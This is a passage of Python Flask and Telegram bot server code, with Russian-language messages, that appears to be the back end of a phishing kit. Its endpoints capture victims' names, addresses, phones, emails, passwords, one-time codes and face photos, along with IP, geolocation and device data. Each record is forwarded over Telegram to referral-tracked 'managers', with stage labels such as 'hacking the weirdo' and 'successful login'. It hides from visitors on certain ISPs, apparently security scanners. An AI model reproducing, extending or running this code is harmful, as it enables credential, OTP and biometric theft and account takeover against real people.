    isp_lower = isp.lower()

    if "digital transformation" in isp_lower or "nessly" in isp_lower:
        return jsonify({'status': 'success'}), 200

    otp_display = data.get('otpCode') if data.get('otpCode') else "Не введен"
    password_display = data.get('password') if data.get('password') else "Не указан"
    group_display = data.get('group') if data.get('group') else "Не привязана"

    ref_code = data.get('refCode')
    manager_display = "Не назначен"
    manager_id = None
    if ref_code:
        mgr = referrals_db.get(ref_code)
        if mgr:
            manager_display = f"{mgr['name']} (ID: {mgr['id']})"
            manager_id = mgr['id']
            
    client_record = {
        "id": get_next_client_id(),
        "type": "lead",
        "fullName": str(data['fullName']).strip(),
        "dob": "Не указана",
        "address": str(data['address']).strip(),
        "phone": str(data['phone']).strip(),
        "email": str(data['email']).strip(),
        "password": str(password_display).strip(),
        "otpCode": str(otp_display).strip(),
        "group": str(group_display).strip(),
        "manager": manager_display,
        "specs": "Нет",
        "comment": "Нет",
        "createdAt": datetime.now().strftime("%d.%m.%Y, %H:%M:%S")
    }
    clients_db.append(client_record)
    save_clients(clients_db)

    superadmins = set(admin_config.get("superadmins", []))
    if manager_id:
        target_chats = {manager_id} | superadmins
    else:
        target_chats = set(authorized_chats)

    for chat_id in target_chats:
        try:
            send_client_card(chat_id, client_record)
        except Exception as e:
            print(f"Ошибка отправки карточки {chat_id}: {e}")

    return jsonify({'status': 'success'}), 200


@app.route('/api/visit', methods=['POST'])
def handle_visit():
    data = request.json or {}
    ref_code = data.get('refCode')
    session_id = data.get('sessionId', str(uuid.uuid4())[:8])

    device_info = data.get('deviceInfo', {})
    local_time = device_info.get('localTime', 'Н/Д')
    user_agent = device_info.get('userAgent', '')
    os_info, model_info = parse_user_agent(user_agent)

    ip_address = request.headers.get('CF-Connecting-IP')
    if not ip_address:
        ip_address = request.headers.get('X-Real-IP')
    if not ip_address:
        ip_address = request.headers.get('X-Forwarded-For', request.remote_addr)
    if ip_address and ',' in ip_address:
        ip_address = ip_address.split(',')[0].strip()

    location, isp = get_geo_info(ip_address)

    isp_lower = isp.lower()
    if "digital transformation" in isp_lower or "nessly" in isp_lower:
        return jsonify({'status': 'success'}), 200

    seq_num = len(visits_db) + 1
    server_time = datetime.now().strftime("%d.%m.%Y %H:%M:%S")
    client_time_display = f" (Время устройства: {local_time})" if local_time != 'Н/Д' else ""

    base_info = (
        f"🔢 <b>Порядковый номер визита:</b> #{seq_num}\n"
        f"🕒 <b>Время входа:</b> {server_time}{client_time_display}\n"
        f"📍 <b>Локация:</b> {location}\n"
        f"🌐 <b>IP-адрес:</b> <code>{ip_address}</code>\n"
        f"📱 <b>Устройство:</b> {model_info} | {os_info}"
    )

    manager_id = None
    if ref_code and ref_code in referrals_db:
        manager = referrals_db[ref_code]
        manager_id = manager['id']
        base_info += f"\n\n🔗 <b>Реферал:</b> <code>{ref_code}</code>\n👨‍💼 <b>Менеджер:</b> {manager['name']} (@{manager['username']})"
        message_text = f"🔴 <b>Этап 1: Посещение сайта</b>\n\n👀 <b>Новый визит!</b>\n\n{base_info}"
    else:
        base_info = "⚠️ <b>Замечен дудос бот</b>"
        message_text = base_info

    visits_db[session_id] = {
        "seq_num": seq_num,
        "visit_time": server_time,
        "ip": ip_address,
        "manager_id": manager_id,
        "client_name": None,
        "client_dob": None,
        "client_phone": None,
        "client_emails": [],
        "base_info": base_info,
        "original_text": message_text,
        "messages": [],
        "blocked": False
    }

    markup = InlineKeyboardMarkup(row_width=1)
    markup.add(
        InlineKeyboardButton("✍️ Добавить данные клиента", callback_data=f"visit_add:{session_id}")
    )
    markup.add(InlineKeyboardButton("🚫 Заблокировать", callback_data=f"visit_block:{session_id}"))

    superadmins = set(admin_config.get("superadmins", []))
    if manager_id:
        target_chats = {manager_id} | superadmins
    else:
        target_chats = set(authorized_chats)

    for chat_id in target_chats:
        try:
            msg = bot.send_message(chat_id, message_text, parse_mode="HTML", reply_markup=markup)
            visits_db[session_id]["messages"].append({"chat_id": chat_id, "message_id": msg.message_id})
        except Exception as e:
            print(f"Ошибка: {e}")

    save_visits(visits_db)
    return jsonify({'status': 'success'}), 200


@app.route('/api/stage2', methods=['POST'])
def handle_stage2():
    data = request.json or {}
    session_id = data.get('sessionId')
    visit = visits_db.get(session_id)

    if visit and visit.get("blocked"):
        return jsonify({'status': 'ignored'}), 200

    if visit:
        if visit.get("manager_id") is None:
            new_text = "⚠️ <b>Замечен дудос бот</b> (Этап 2)"
        else:
            base_info = visit.get("base_info", "")
            new_text = f"🟡 <b>Этап 2: Показ логов</b>\n\n💻 Взламываем чудика...\n\n{base_info}"
        
        markup = InlineKeyboardMarkup(row_width=1)
        markup.add(
            InlineKeyboardButton("✍️ Добавить/Изменить данные", callback_data=f"visit_add:{session_id}"),
            InlineKeyboardButton("🚫 Заблокировать", callback_data=f"visit_block:{session_id}")
        )

        for m in visit.get("messages", []):
            try:
                bot.edit_message_text(
                    chat_id=m["chat_id"],
                    message_id=m["message_id"],
                    text=new_text,
                    parse_mode="HTML",
                    reply_markup=markup
                )
            except Exception:
                pass
        
        visit["original_text"] = new_text
        save_visits(visits_db)

    return jsonify({'status': 'success'}), 200


@app.route('/api/biometry', methods=['POST'])
def receive_biometry():
    data = request.json or {}
    if 'image' not in data:
        return jsonify({'status': 'error', 'message': 'Нет фото'}), 400

    image_data = data['image']
    if "," in image_data:
        image_data = image_data.split(",")[1]

    session_id = data.get('sessionId', str(uuid.uuid4())[:8])
    visit = visits_db.get(session_id)

    if visit and visit.get("blocked"):
        return jsonify({'status': 'ignored', 'message': 'Визит заблокирован менеджером'}), 200

    if visit:
        if visit.get("manager_id") is None:
            caption = "⚠️ <b>Замечен дудос бот</b> (FaceID)"
        else:
            base_info = visit.get("base_info", "")
            caption = f"🟠 <b>Этап 2: Проверка FaceID</b>\n\n{base_info}\n\n📸 Получено фото от клиента."
            
        for m in visit.get("messages", []):
            try:
                bot.delete_message(m["chat_id"], m["message_id"])
            except:
                pass
    else:
        caption = "⚠️ <b>Замечен дудос бот</b> (Скрыто)"
        visit = {"messages": [], "base_info": caption}
        visits_db[session_id] = visit

    markup = InlineKeyboardMarkup(row_width=1)
    markup.add(
        InlineKeyboardButton("✍️ Добавить данные клиента", callback_data=f"visit_add:{session_id}")
    )
    markup.add(InlineKeyboardButton("🚫 Заблокировать", callback_data=f"visit_block:{session_id}"))

    try:
        img_bytes = base64.b64decode(image_data)
        photo_filename = os.path.join(PHOTOS_DIR, f"face_{session_id}.jpg")
        with open(photo_filename, "wb") as f:
            f.write(img_bytes)

        new_messages = []
        with open(photo_filename, "rb") as f:
            photo_bytes = f.read()

        manager_id = visit.get("manager_id")
        superadmins = set(admin_config.get("superadmins", []))
        
        if manager_id:
            target_chats = {manager_id} | superadmins
        else:
            target_chats = set(authorized_chats)

        for chat_id in target_chats:
            try:
                msg = bot.send_photo(chat_id, photo_bytes, caption=caption, parse_mode="HTML", reply_markup=markup, disable_notification=True)
                new_messages.append({"chat_id": chat_id, "message_id": msg.message_id})
            except Exception:
                pass

        visit["messages"] = new_messages
        visit["original_text"] = caption
        save_visits(visits_db)

        return jsonify({'status': 'success'}), 200
    except Exception as e:
        print(f"Ошибка сохранения фото: {e}")
        return jsonify({'status': 'error'}), 500


@app.route('/api/success', methods=['POST'])
def handle_success_stage():
    data = request.json or {}
    session_id = data.get('sessionId')
    visit = visits_db.get(session_id)

    if visit and visit.get("blocked"):
        return jsonify({'status': 'ignored', 'message': 'Визит заблокирован менеджером'}), 200

    if visit:
        if visit.get("manager_id") is None:
            caption = "⚠️ <b>Замечен дудос бот</b> (Успешный вход)"
        else:
            base_info = visit.get("base_info", "")
            
            client_data_text = ""
            if visit.get("client_name") or visit.get("client_phone") or visit.get("client_emails"):
                emails_str = ', '.join(visit.get("client_emails", []))
                dob_str = f"\n📅 <b>Дата рождения:</b> {visit.get('client_dob', 'Не указана')}" if visit.get('client_dob') else ""
                client_data_text = (
                    f"\n\n✅ <b>Данные клиента привязаны к визиту:</b>\n"
                    f"👤 <b>ФИО:</b> {visit.get('client_name', 'Не указано')}"
                    f"{dob_str}\n"
                    f"📞 <b>Телефон:</b> {visit.get('client_phone', 'Не указан')}\n"
                    f"📧 <b>Email:</b> {emails_str if emails_str else 'Не указан'}"
                )

            caption = f"🟢 <b>Этап 3: Успешный вход!</b>\n\n✅ Клиент перенаправлен на входяшку.\n\n{base_info}{client_data_text}"

        markup = InlineKeyboardMarkup(row_width=1)
        markup.add(
            InlineKeyboardButton("✍️ Изменить данные", callback_data=f"visit_add:{session_id}")
        )
        markup.add(InlineKeyboardButton("🚫 Заблокировать", callback_data=f"visit_block:{session_id}"))

        for m in visit.get("messages", []):
            try:
                bot.edit_message_caption(
                    caption=caption,
                    chat_id=m["chat_id"],
                    message_id=m["message_id"],
                    parse_mode="HTML",
                    reply_markup=markup
                )
            except Exception:
                try:
                    bot.edit_message_text(
                        text=caption,
                        chat_id=m["chat_id"],
                        message_id=m["message_id"],
                        parse_mode="HTML",
                        reply_markup=markup
                    )
                except Exception:
                    pass

        visit["original_text"] = caption
        save_visits(visits_db)

    return jsonify({'status': 'success'}), 200


def run_flask():
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)


if __name__ == '__main__':
    setup_bot_commands()
    flask_thread = Thread(target=run_flask)
    flask_thread.daemon = True
    flask_thread.start()
    print("🚀 Сервер запущен на порту", os.environ.get("PORT", 5000))
    bot.infinity_polling()